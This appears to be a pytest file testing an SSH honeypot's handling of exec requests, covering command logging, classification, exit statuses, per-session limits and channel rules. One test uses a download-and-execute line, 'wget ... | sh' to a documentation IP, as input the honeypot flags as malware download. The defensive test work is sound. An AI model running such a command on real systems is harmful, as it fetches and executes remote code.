"""Commands sent with an exec request, as in: ssh host 'uname -a'"""
import asyncio
import json

import asyncssh
import pytest
from asyncssh.packet import String

from app import session
from app.utils import EventType
from tests.helpers import TIMEOUT, USERNAME, connect_ssh, logged_commands

UNAME_A = "Linux ubuntu 5.15.0-89-generic"


async def run(conn, command, **kwargs):
    return await asyncio.wait_for(conn.run(command, **kwargs), TIMEOUT)


@pytest.fixture
def log_gate(database, monkeypatch):
    """Hold command events back until the returned event is set, so a command stays unfinished."""
    gate = asyncio.Event()
    log_event = database.log_event

    async def held_back(event):
        if event.event_type is EventType.COMMAND:
            await gate.wait()
        return await log_event(event)

    monkeypatch.setattr(database, "log_event", held_back)
    return gate


async def test_exec_command_is_run_and_logged(start_server, database):
    port = await start_server()

    async with connect_ssh(port) as conn:
        result = await run(conn, "uname -a")

    assert result.stdout.startswith(UNAME_A)
    # Without a terminal there is no prompt, banner or carriage return.
    assert result.stdout.endswith("GNU/Linux\n")
    assert "\r" not in result.stdout
    assert result.exit_status == 0

    assert await logged_commands(database) == ["uname -a"]
    row = next(row for row in await database.query_recent_logs() if row["event_type"] == "command")
    assert (row["protocol"], row["dst_port"], row["classification"]) == ("ssh", port, "reconnaissance")
    assert json.loads(row["parsed"]) == {"cmd": "uname -a"}


async def test_exec_with_a_terminal(start_server, database):
    port = await start_server()

    async with connect_ssh(port) as conn:
        result = await run(conn, "whoami", term_type="xterm")

    assert result.stdout == f"{USERNAME}\r\n"
    assert result.exit_status == 0
    assert await logged_commands(database) == ["whoami"]


async def test_the_whole_command_is_logged_even_if_the_shell_cannot_run_it(start_server, database):
    port = await start_server()
    command = "uname -a; wget http://198.51.100.7/a.sh | sh"

    async with connect_ssh(port) as conn:
        await run(conn, command)

    assert await logged_commands(database) == [command]
    row = next(row for row in await database.query_recent_logs() if row["event_type"] == "command")
    assert row["classification"] == "critical_activity"
    assert "malware_download" in json.loads(row["details"])["tags"]


@pytest.mark.parametrize("command, status", [
    ("cd /tmp", 0),
    ("frobnicate -x", 127),
    ("cd /nope", 1),
    ("exit 3", 3),
])
async def test_exit_status(start_server, database, command, status):
    port = await start_server()

    async with connect_ssh(port) as conn:
        result = await run(conn, command)

    assert result.exit_status == status
    assert await logged_commands(database) == [command]


async def test_each_line_is_a_command_in_the_same_shell(start_server, database):
    port = await start_server()

    async with connect_ssh(port) as conn:
        result = await run(conn, "cd /tmp\r\n\npwd\n")

    assert result.stdout == "/tmp\n"
    assert await logged_commands(database) == ["cd /tmp", "pwd"]


async def test_exit_ends_the_channel_and_not_the_connection(start_server, database):
    port = await start_server()

    async with connect_ssh(port) as conn:
        first = await run(conn, "exit\nwhoami")
        second = await run(conn, "pwd")

    assert first.stdout == ""
    assert second.stdout == f"/home/{USERNAME}\n"
    assert await logged_commands(database) == ["exit", "pwd"]


async def test_exec_requests_share_the_command_limit(start_server, database, monkeypatch):
    monkeypatch.setattr(session, "MAX_COMMANDS_PER_SESSION", 3)
    port = await start_server()

    async with connect_ssh(port) as conn:
        for _ in range(3):
            await run(conn, "whoami")
        await run(conn, "whoami")
        await asyncio.wait_for(conn.wait_closed(), TIMEOUT)

    assert await logged_commands(database) == ["whoami"] * 3


async def test_lines_of_one_exec_request_count_toward_the_limit(start_server, database, monkeypatch):
    monkeypatch.setattr(session, "MAX_COMMANDS_PER_SESSION", 3)
    port = await start_server()

    async with connect_ssh(port) as conn:
        await run(conn, "whoami\n" * 10)
        await asyncio.wait_for(conn.wait_closed(), TIMEOUT)

    assert await logged_commands(database) == ["whoami"] * 3


async def test_a_long_command_is_cut_like_a_typed_one(start_server, database):
    port = await start_server()

    async with connect_ssh(port) as conn:
        await run(conn, "A" * 100_000)

    assert await logged_commands(database) == ["A" * session.MAX_COMMAND_LENGTH]


async def test_a_blank_command_is_not_logged(start_server, database):
    port = await start_server()

    async with connect_ssh(port) as conn:
        result = await run(conn, "  \n \n")

    assert (result.stdout, result.exit_status) == ("", 0)
    assert await logged_commands(database) == []


async def test_exec_is_refused_without_a_grant(start_server, database, auth_manager):
    port = await start_server()

    async with connect_ssh(port) as conn:
        auth_manager._granted.clear()
        with pytest.raises(asyncssh.ChannelOpenError, match="Session request failed"):
            await run(conn, "whoami")

    assert await logged_commands(database) == []


async def test_input_to_an_exec_command_is_not_run(start_server, database, log_gate):
    port = await start_server()

    async with connect_ssh(port) as conn:
        first = await conn.create_process("whoami")
        first.stdin.write("uname\n")
        # A reply from the server shows that it has read the input sent before.
        second = await conn.create_process("pwd")
        log_gate.set()
        result = await asyncio.wait_for(first.wait(), TIMEOUT)
        await asyncio.wait_for(second.wait(), TIMEOUT)

    assert result.stdout == f"{USERNAME}\n"
    assert sorted(await logged_commands(database)) == ["pwd", "whoami"]


@pytest.mark.parametrize("second_request", ["exec", "shell"])
async def test_a_channel_runs_one_request_only(start_server, database, log_gate, second_request):
    port = await start_server()
    args = [String("id")] if second_request == "exec" else []

    async with connect_ssh(port) as conn:
        process = await conn.create_process("whoami")
        # The client library has no call for a second request on a channel.
        accepted = await asyncio.wait_for(
            process.channel._make_request(second_request.encode(), *args), TIMEOUT)
        log_gate.set()
        result = await asyncio.wait_for(process.wait(), TIMEOUT)

    assert not accepted
    assert result.stdout == f"{USERNAME}\n"
    assert await logged_commands(database) == ["whoami"]
